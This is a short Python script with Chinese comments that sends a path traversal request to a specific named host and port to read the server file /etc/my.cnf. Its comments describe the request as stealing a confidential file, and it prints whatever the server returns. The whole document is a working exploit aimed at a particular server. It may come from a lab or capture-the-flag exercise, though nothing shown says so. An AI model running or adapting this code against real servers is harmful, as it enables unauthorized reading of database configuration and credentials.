#加载武器库
import http.client

#建立一个能够连接目标地点 (Ip address/port) 的工具 (random name)

sea=http.client.HTTPConnection("bc.zhibangyang.cn",25369)

#工具发出请求指定的地址那帮我把机密文件偷出来
sea.request("GET","/icons/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/my.cnf")

#机密文件的获取来自于工具返回的响应
seafile=sea.getresponse()

#把相应回来的相应文件打印
print(seafile.read().decode())
